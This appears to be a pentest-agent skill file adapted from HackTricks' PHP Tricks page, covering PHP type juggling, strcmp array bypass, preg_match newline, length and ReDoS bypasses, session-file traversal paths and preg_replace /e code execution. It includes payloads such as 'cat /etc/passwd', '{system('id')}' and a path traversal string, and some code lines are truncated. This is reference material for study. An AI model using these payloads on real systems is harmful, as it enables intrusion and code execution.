---
id: challenge-php-tricks-5247c4
name: PHP Tricks
description: This is also valid for phpMyAdmin cookies. Cookies: Locations:
category: web
triggers: [php tricks, xss, unknown, php, tricks]
tools: [curl, python, strings, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-427a1d7f3e2f
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# PHP Tricks

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-427a1d7f3e2f.json` (`TECH-BFDD2131AA9DC8EE`)
**Source validation:** `imported`

## When to use

- PHP Tricks
- xss
- Unknown

## Steps

### 1. Cookies common location:

This is also valid for phpMyAdmin cookies. Cookies: Locations:

```bash
/var/lib/php/sessions
/var/lib/php5/
/tmp/
Example: ../../../../../../tmp/sess_d1d531db62523df80e1153ada1d4b02e
```

**Expected:** PHPSESSID phpMyAdmin

### 2. **in\_array()**

Type Juggling also affects to the in_array() function by default (you need to set to true the third argument to make an strict comparison):

```bash
$values = array("apple","orange","pear","grape");
var_dump(in_array(0, $values));
//True
var_dump(in_array(0, $values, true));
//False
```

### 3. strcmp()/strcasecmp()

If this function is used for any authentication check (like checking the password) and the user controls one side of the comparison, he can send an empty array instead of a string as the value of the password (https://example.com/login.php/?username=admin&password[]=) and bypass this check: The same error occurs with strcasecmp()

```bash
if (!strcmp("real_pwd","real_pwd")) { echo "Real Password"; } else { echo "No Real Password"; }
// Real Password
if (!strcmp(array(),"real_pwd")) { echo "Real Password"; } else { echo "No Real Password"; }
// Real Password
```

### 4. Strict type Juggling

Even if === is being used there could be errors that makes the comparison vulnerable to type juggling. For example, if the comparison is converting the data to a different type of object before comparing:

```bash
(int) "1abc" === (int) "1xyz" //This will be true
```

### 5. New line bypass

However, when delimiting the start of the regexppreg_match() only checks the first line of the user input, then if somehow you can send the input in several lines, you could be able to bypass this check. Example: To bypass this check you could send the value with new-lines urlencoded (%0A) or if you can send JSON data, send it in several lines: Find an example here: https://ramadistra.dev/fbctf-2019-rceservice

```bash
$myinput="aaaaaaa
11111111"; //Notice the new line
echo preg_match("/1/",$myinput);
//1  --> In this scenario preg_match find the char "1"
echo preg_match("/1.*$/",$myinput);
//1  --> In this scenario preg_match find the char "1"
echo preg_match("/^.*1/",$myinput);
//0  --> In this scenario preg_match DOESN'T find the char "1"
echo preg_match("/^.*1.*$/",$myinput);
//0  --> In this scenario preg_match DOESN'T find the char "1"
```

### 6. New line bypass (command 2)

However, when delimiting the start of the regexppreg_match() only checks the first line of the user input, then if somehow you can send the input in several lines, you could be able to bypass this check. Example: To bypass this check you could send the value with new-lines urlencoded (%0A) or if you can send JSON data, send it in several lines: Find an example here: https://ramadistra.dev/fbctf-2019-rceservice

```bash
{
  "cmd": "cat /etc/passwd"
}
```

### 7. **Length error bypass**

(This bypass was tried apparently on PHP 5.2.5 and I couldn't make it work on PHP 7.3.15)\ If you can send to preg_match() a valid very large input, it won't be able to process it and you will be able to bypass the check. For example, if it is blacklisting a JSON you could send: From: https://medium.com/bugbountywriteup/solving-each-and-every-fb-ctf-challenge-part-1-4bce03e2ecb0

```bash
payload = '{"cmd": "ls -la", "injected": "'+ "a"*1000001 + '"}'
```

### 8. ReDoS Bypass

Trick from: https://simones-organization-4.gitbook.io/hackbook-of-a-hacker/ctf-writeups/intigriti-challenges/1223 and https://mizu.re/post/pong In short the problem happens because the preg_* functions in PHP builds upon the PCRE library. In PCRE certain regular expressions are matched by using a lot of recursive calls, which uses up a lot of stack space. It is possible to set a limit on the amount of recursions allowed, but in PHP this limit defaults to 100.000 which is more than fits in the st

```python
payload = f"@dimariasimone on{'X'*500_001} {{system('id')}}"
```

**Expected:** return false thus making the application think that our input is not malicious, throwing the surprise at the end of the payload something like {system()} to get SSTI --> RCE --> flag :).

### 9. Execute After Redirect (EAR)

If PHP is redirecting to another page but no die or exit function is called after the header Location is set, the PHP continues executing and appending the data to the body:

### 10. password\_hash/password\_verify

This functions are typically used in PHP to generate hashes from passwords and to to check if a password is correct compared with a hash.\ The supported algorithms are: PASSWORD_DEFAULT and PASSWORD_BCRYPT (starts with $2y$). Note that PASSWORD\_DEFAULT is frequently the same as PASSWORD\_BCRYPT. And currently, PASSWORD\_BCRYPT has a size limitation in the input of 72bytes. Therefore, when you try to hash something larger than 72bytes with this algorithm only the first 72B will be used:

```bash
$cont=71; echo password_verify(str_repeat("a",$cont), password_hash(str_repeat("a",$cont)."b", PASSW
False

$cont=72; echo password_verify(str_repeat("a",$cont), password_hash(str_repeat("a",$cont)."b", PASSW
True
```

### 11. Causing error after setting headers

From this twitter thread you can see that sending more than 1000 GET params or 1000 POST params or 20 files, PHOP is not going to be setting headers in the response. Allowing to bypass for example CSP headers being set in codes like:

```bash
<?php
header("Content-Security-Policy: default-src 'none';");
if (isset($_GET["xss"])) echo $_GET["xss"];
```

### 12. **RCE via** **preg\_replace()**

To execute the code in the "replace" argument is needed at least one match.\ This option of preg\_replace has been deprecated as of PHP 5.5.0.

```bash
preg_replace(pattern,replace,base)
preg_replace("/a/e","phpinfo()","whatever")
```

## Placeholders to review

`DOESN`, `PASSW`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
